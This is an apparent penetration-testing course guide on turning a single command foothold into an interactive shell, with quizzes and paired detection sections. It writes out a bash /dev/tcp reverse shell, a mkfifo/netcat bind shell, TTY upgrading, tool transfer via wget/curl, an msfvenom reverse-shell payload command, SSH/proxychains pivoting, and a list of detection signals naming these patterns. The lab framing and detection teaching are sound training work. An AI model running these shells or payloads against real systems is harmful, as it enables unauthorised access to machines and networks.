---
title: 'Shells and your first foothold: turn one command into a shell you can work in'
seoTitle: 'Shells and your first foothold'
date: '2026-12-28'
stage: '04'
order: 1
level: 'Intermediate'
cheatsheet: 'shells-file-transfer-pivoting'
summary: 'You found a way to run one command on a target. This turns that into a real interactive shell: catch a reverse shell, fall back to a bind shell, fix the broken TTY, move your tools across, and read the exact trail each step leaves in the logs.'
---

A bug gave you a way to run one command on a target. A web app that runs your input, a vulnerable service, a password that works over SSH — the door does not matter here. What matters is the next move: turning that one command into a **shell** you can actually work in, and knowing what that move looks like from the defender's side.

Getting that first command is the job of the recon and web-app guides. This guide starts the moment you have it.

:::lab What you need
A Linux VM you own, with `nc` (netcat), `python3` and `bash` — every target in this course has them. Work on **one** VM: the "attacker" listener and the "target" command run on the same machine, so both addresses are `127.0.0.1`. On two real machines, put your attacker VM's IP wherever you see `127.0.0.1`. Only ever do this on a machine you own or are allowed to test.
:::

Everything below was run on a normal, low-privilege user called `leo` — the same unprivileged foothold you escalate to root in the next guide. You are not root yet. That is the point.

## What a shell really is

A **foothold** is any way to run commands on a machine. A **shell** is an interactive session on top of that — you type a command, you see its output, as if you were sitting at the machine's keyboard.

The jump from one to the other is small: your single command runs a *second* command whose only job is to open a shell and connect it back to you. There are two directions that connection can go.

| Type | Who connects to whom | Use it when | What blocks it |
| --- | --- | --- | --- |
| Reverse shell | the target dials back to you | almost always — outbound traffic is usually allowed | strict egress filtering (uncommon) |
| Bind shell | you connect to a port the target opens | you can reach the target but it cannot dial out | an inbound firewall on the target (common) |

Reverse is the default because of one fact about networks: a firewall usually watches what comes *in* far more closely than what goes *out*. A server is allowed to make outbound connections for updates and APIs, so a shell that dials out blends in. A bind shell opens a brand-new listening port on the target, which both stands out and is the exact thing an inbound firewall drops.

:::warning
A reverse or bind shell on a machine you do not own or have written permission to test is unauthorised access, full stop. Every command here is for your own lab.
:::

:::question
Your target is a web server behind a firewall that blocks almost all inbound traffic but lets the server reach the internet. Reverse shell or bind shell, and why?
--choices
- [x] Reverse — outbound is allowed, so the target dials back; a bind shell's new port would be unreachable
- [ ] Bind — it opens a port the firewall will happily let you reach from outside
- [ ] Bind — inbound is blocked, so a new listening port is the only way in
- [ ] Either works the same, since the firewall treats both directions alike
--hint
Which direction does the firewall leave open — into the server, or out of it?
--answer
A reverse shell. The firewall blocks inbound, so a bind shell's new listening port would be unreachable. Outbound is allowed, so the target can dial back to your listener.
:::

## Catch a reverse shell

You start a listener on your machine and wait. The target's one command opens a `bash` session and wires its input and output to a connection back to your listener. When it lands, whatever you type goes to the target and its output comes back to you.

::do

On your machine, start the listener:

```bash
nc -lvnp 4444
```

`-l` listen, `-v` be verbose so you see the connection, `-n` no DNS, `-p 4444` the port. `4444` is just a free high port — `443` and `53` are popular because they blend into normal web and DNS traffic.

Then, through your foothold, run this one command on the target:

```bash
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
```

Piece by piece: `bash -i` starts an interactive shell; `/dev/tcp/127.0.0.1/4444` is a bash feature that opens a TCP connection as if it were a file; `>&` sends the shell's output **and** its errors into that connection; `0>&1` sends the connection's incoming data back in as the shell's input. The result is a full bash session flowing over the socket.

Back on your listener, the session lands:

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 44418
bash: cannot set terminal process group (27913): Inappropriate ioctl for device
bash: no job control in this shell
leo@vm:~/app$ id
uid=30033(leo) gid=30033(leo) groups=30033(leo)
leo@vm:~/app$ hostname
vm
leo@vm:~/app$ pwd
/home/leo/app
leo@vm:~/app$ exit
exit
```

You are now running commands on the target as `leo`. Notice the two warning lines: `no job control in this shell`. That is a **dumb shell** — no arrow keys, no tab-complete, and Ctrl-C will kill the whole thing. You fix that in [Make the shell usable](/guides/shells-and-your-first-foothold/make-the-shell-usable/).

:::detection Find your trail
The connection is the giveaway. On the target, look at the shell process's open files with `ss`:

```text
ESTAB 0 0 127.0.0.1:44418 127.0.0.1:4444 users:(("bash",pid=27915,fd=255),("bash",pid=27915,fd=2),("bash",pid=27915,fd=1),("bash",pid=27915,fd=0))
```

Read the `bash` process's file descriptors: `fd=0` (input), `fd=1` (output) and `fd=2` (errors) are all the **same network socket**. A normal shell has those three on a terminal. A shell with its standard input and output pointed at a socket is, almost by definition, a shell talking to someone over the network.

The same thing seen from the process table, `ls -l /proc/<pid>/fd`:

```text
0 -> socket:[4411]
1 -> socket:[4411]
2 -> socket:[4411]
255 -> socket:[4411]
```

This is one of the loudest signals in detection: a service that has no business dialling out (a web or database process) spawns `bash` which then makes an outbound connection to a high port. You turn exactly this into a rule in [detection engineering with Sigma](/guides/detection-engineering-with-sigma/).
:::

:::question
On the target, `ss` shows a `bash` process whose file descriptors 0, 1 and 2 all point at the same socket. Why is that nearly always a reverse shell and not normal activity?
--choices
- [x] A normal shell's input and output are a terminal; here all three streams are a network socket, so it is driven over the network
- [ ] Because `bash` can never legitimately open a network socket at all
- [ ] Because file descriptor 255 is reserved for malicious programs
- [ ] Because a normal shell keeps its three streams on three different sockets
--hint
Where do a normal shell's input and output go?
--answer
A normal shell reads keystrokes from a terminal and writes to that terminal. Here all three standard streams are a network socket instead, which means the shell is being driven over the network — the shape of a reverse shell.
:::

## A bind shell when reverse is blocked

Sometimes the target genuinely cannot dial out, but you can still reach a port on it. Then you flip the direction: the target opens a listener and serves a shell, and you connect **in**.

::do

The netcat shipped on most Linux today is the OpenBSD version, which removed the old `-e` "run a program" flag. So you build the shell with a named pipe instead. On the target:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp 4445 > /tmp/f
```

The pipe loops the shell's output into `nc` and `nc`'s input back into the shell. Then, from your machine, connect to it:

```bash
nc -v 127.0.0.1 4445
```

```text
Connection to 127.0.0.1 4445 port [tcp/*] succeeded!
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=30033(leo) gid=30033(leo) groups=30033(leo)
$ uname -m
x86_64
```

It works, but notice the cost: the target now has a new open port that anyone can connect to, including the blue team, and it is usually the inbound firewall that stops you reaching it in the first place. Reach for a bind shell only when a reverse shell cannot get out.

:::detection Find your trail
A bind shell is a **new listening socket** on an odd port, owned by an account that has no reason to be listening. `ss -tlnp` on the target:

```text
LISTEN 0 1 0.0.0.0:4445 0.0.0.0:* users:(("nc",pid=27941,fd=3))
```

A web or app user suddenly running `nc` in `LISTEN` state is abnormal on its own. Baselining which processes are *expected* to listen, and alerting on the rest, catches this without needing to know the port in advance.
:::

:::question
Why is a bind shell usually a worse choice than a reverse shell on a firewalled target?
--choices
- [x] It opens a new listening port, which an inbound firewall usually blocks and which is loud and easy to spot
- [ ] It sends your password to the target in clear text
- [ ] It only works on Windows targets, never on Linux
- [ ] It dials out to your listener, which egress filtering almost always blocks
--hint
Think about what a bind shell adds to the target, and what a firewall watches most closely.
--answer
A bind shell opens a new listening port on the target. Inbound traffic is what firewalls filter most tightly, so you often cannot even reach that port, and the open port is loud and easy to spot. A reverse shell dials outward, which is usually allowed and blends in.
:::

## Make the shell usable

The shell you caught is crippled. It told you so: `no job control in this shell`, and `tty` reports it is `not a tty`. No arrow keys, no tab-complete, Ctrl-C kills the session instead of the running command, and anything that insists on a real terminal — `ssh`, `su`, `sudo`, a full-screen editor — refuses to run. That last one matters: you cannot even try `sudo` until you fix this.

::do

Upgrade it to a proper terminal. In the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then press Ctrl-Z to background the session. On **your own machine**, run:

```bash
stty raw -echo; fg
```

Back in the shell, set the terminal type:

```bash
export TERM=xterm
```

The proof is in `tty`. Before the upgrade it is not a terminal; after the `pty.spawn`, it is a real pseudo-terminal:

```text
before:  not a tty
after:   /dev/pts/0
```

What each step does: `pty.spawn` gives the shell a real pseudo-terminal, so programs that demand one now work. The `stty raw -echo` on your side stops your own terminal from interfering and passes every keystroke straight through, which is what brings back arrows, tab-complete and a Ctrl-C that only stops the current command. If the screen size looks wrong, set it with `stty rows 50 cols 200` inside the shell.

:::question
Right after catching the shell you ran `sudo -l` and nothing happened. After the TTY upgrade it works. What changed?
--choices
- [x] `sudo` needs a real terminal to prompt; the dumb shell had none, and `pty.spawn` gave it a real pseudo-terminal
- [ ] The TTY upgrade gave you root, so `sudo` no longer needed to ask
- [ ] `sudo -l` only works over an encrypted connection, which the upgrade added
- [ ] The upgrade installed `sudo`, which the target did not have before
--hint
What does `sudo` demand before it will prompt for a password?
--answer
`sudo` needs a real terminal to prompt for a password securely, and the dumb shell had none — `tty` said "not a tty". The `pty.spawn` step gives the shell a real pseudo-terminal (`/dev/pts/0`), so `sudo` and other terminal-only tools will run.
:::

## Move your tools onto the box

Your shell is bare. The enumeration scripts and binaries you want to run live on your machine, not the target. The target can almost always pull a file over HTTP, so serve it from your side and fetch it from theirs.

::do

On your machine, in the folder that holds the file:

```bash
python3 -m http.server 8000
```

On the target, download it:

```bash
wget http://127.0.0.1:8000/enum.sh -O /tmp/enum.sh
```

```text
saved:
-rw-r--r-- 1 leo leo 70 Dec 28 07:28 enum.sh
#!/bin/sh
```

`curl -o /tmp/enum.sh http://127.0.0.1:8000/enum.sh` does the same if `wget` is missing.

No `wget` or `curl` at all? Encode the file to text on your side, paste it in, and decode it on the target. On your machine:

```bash
base64 -w0 enum.sh
```

That prints one long line (`IyEvYmluL3NoCiMgZW51bWVy...`). On the target, paste it between quotes and decode:

```bash
echo 'IyEvYmluL3NoCiMg...' | base64 -d > /tmp/enum.sh
```

The decoded file matches the original byte for byte — useful for small scripts when nothing else is available.

:::detection Find your trail
Your HTTP server logs every pull:

```text
127.0.0.1 - - [28/Dec/2026 07:28:35] "GET /enum.sh HTTP/1.1" 200 -
```

But the stronger signal is on the **target**: a `wget` or `curl` process reaching out to a high port, a new file landing in a world-writable directory like `/tmp`, and very often that file being made executable and run moments later. That chain — download, `chmod +x`, execute from `/tmp` — is a classic alert, because almost nothing legitimate does all three in a row.
:::

:::question
You download a tool to the target and run it. A defender watching only your attacker machine's web-server log sees one thing; a defender watching the target sees more. What does the target-side defender see that the log alone misses?
--choices
- [x] The whole chain: a service account runs `wget`/`curl`, a file lands in `/tmp`, is made executable and run
- [ ] Nothing more — both sides see only the single GET request
- [ ] The attacker's real name and IP address behind the proxy
- [ ] The full contents of the attacker's home directory
--hint
The log is just a GET line. What actually happened on the target after the file arrived?
--answer
The target-side defender sees the whole behaviour: a service account running `wget`/`curl` to a high port, a new file written to `/tmp`, and that file being made executable and executed. The attacker's web log only shows a GET; the real story — a file fetched and run — is on the target.
:::

## A payload when a one-liner won't do

A `bash` one-liner is perfect for a Linux target with bash. It falls apart when the target is Windows, or has no bash, or when a tool expects a real payload **file** to deliver. Then you build one with `msfvenom`, part of Metasploit.

The command names the payload, your listener's address, and the output format:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 -f elf -o shell.elf
```

For Windows you swap the payload and format, for example `-p windows/x64/meterpreter/reverse_tcp -f exe -o shell.exe`, and catch it with Metasploit's `multi/handler` instead of plain `nc`.

:::warning
A stock `msfvenom` payload is one of the most heavily signatured things you can put on a disk. Antivirus and EDR know its exact byte patterns, so it is often caught the instant it is written. That is not a reason to skip it — it is the reason it is worth understanding. The patterns AV matches are exactly what detection engineering studies, and learning to read what a payload leaves behind is the same skill from the other chair.
:::

This payload was not generated in this lab — Metasploit is not installed here, and the bytes differ on every build, so there is no fixed output to show. Build one in your own lab and run it past a scanner to see what gets flagged.

## Pivot to what you cannot reach

A foothold often lands you on a machine that can see things you cannot. The web server you shelled can talk to a database host at `10.0.0.50` that is not routable from your attacker VM. A **pivot** uses the foothold as a doorway into that inner network.

If you have SSH access to the foothold, one flag builds a tunnel. A dynamic forward turns the foothold into a SOCKS proxy:

```bash
ssh -D 1080 leo@127.0.0.1
```

Then send other tools through it with `proxychains`, so they reach the inner host as if they were on its network:

```bash
proxychains nmap -sT -Pn 10.0.0.50
```

For a single service, a local forward is simpler — this makes the inner host's port 80 answer on your own `localhost:8080`:

```bash
ssh -L 8080:10.0.0.50:80 leo@127.0.0.1
```

No SSH credentials on the foothold? A small tool like `chisel` builds the same tunnel over HTTP. These need a second, inner host to reach, so there is nothing to capture in a single-VM lab — the commands above are the exact shapes you use on a real engagement. Note the footprint: a long-lived outbound tunnel, and a sudden burst of connections to one inner host from a source that never talks to it, are themselves things a defender can alert on.

:::question
What does a pivot give you that a plain shell on the foothold does not?
--choices
- [x] It lets your own tools reach hosts only the foothold can talk to, by tunnelling through it
- [ ] It upgrades your foothold shell from a normal user to root
- [ ] It hides your reverse shell from the target's antivirus
- [ ] It makes the foothold's shell survive a reboot of the target
--hint
Think about which machines each one can reach.
--answer
A pivot lets your own tools reach hosts that only the foothold can talk to — the inner network you could not route to directly — by tunnelling through the machine you already control.
:::

## Write the detection

Step back from the individual tricks and they all leave the same shape: a program that should not be talking to the network is, or a service that should not spawn a shell did. That shape, not any one command string, is what you alert on.

From everything you captured in this guide, three signals stand out:

```text
1. A shell process (bash, sh) whose stdin/stdout/stderr are a network socket   -> almost always a reverse shell
2. A command line with /dev/tcp/, "bash -i", mkfifo + nc, or nc -e             -> cheap to match, easy to rename around
3. A new listening socket, or an outbound high port, from a service account    -> that account never did this before
```

Signal 2 is tempting because it is a simple string match, but it is the weakest: an attacker renames things, encodes the command, or uses a different language, and the string is gone. Signal 1 and signal 3 describe **behaviour** — a process wired to a socket, an account doing something it never does — which is far harder to dodge. This is the same lesson as the Nmap and SQL-injection detection chapters: match the behaviour, not just the text, and pair a cheap signal with a behavioural one.

Turn these into a working, tested rule in [detection engineering with Sigma](/guides/detection-engineering-with-sigma/).

:::question
A rule matches the exact string `/dev/tcp/` in command lines. Why is that not enough on its own, and what behavioural signal backs it up?
--choices
- [x] The string is trivial to avoid, so back it with behaviour: a shell whose standard streams are a network socket
- [ ] It is enough on its own, since every reverse shell must contain `/dev/tcp/`
- [ ] It fires on normal file access to `/dev`, so it should be deleted
- [ ] It only matches on Windows, so just add a PowerShell copy of the rule
--hint
How hard is it for an attacker to avoid typing `/dev/tcp/`?
--answer
The string is trivial to avoid — a different language, an encoded command, or a bind shell never contains `/dev/tcp/` — so the rule misses anything but the most basic case. Back it with behaviour: a shell process whose standard streams are a network socket, which holds no matter how the shell was created.
:::

## What this guide does not cover

- **The exploit that gives you the first command.** That is recon and the web and service guides. This guide begins the moment you can already run one command.
- **Deep Windows shells** (PowerShell reverse shells, `ConPtyShell`), **C2 frameworks** (Sliver, Cobalt Strike) and **AV/EDR evasion**. Each is a large topic of its own. The goal here is the mechanics every engagement uses, and the trail they leave.

## What to do next

1. You have a shell as a normal user. Now [Linux privilege escalation](/guides/linux-privilege-escalation/) takes that same `leo` shell from a normal user to root.
2. Keep the [Shells, file transfer and pivoting cheatsheet](/cheatsheets/shells-file-transfer-pivoting.pdf) open while these are new.
3. Turn the trail you leave into a real rule in [detection engineering with Sigma](/guides/detection-engineering-with-sigma/).
4. Unfamiliar terms are in the [glossary](/glossary/).
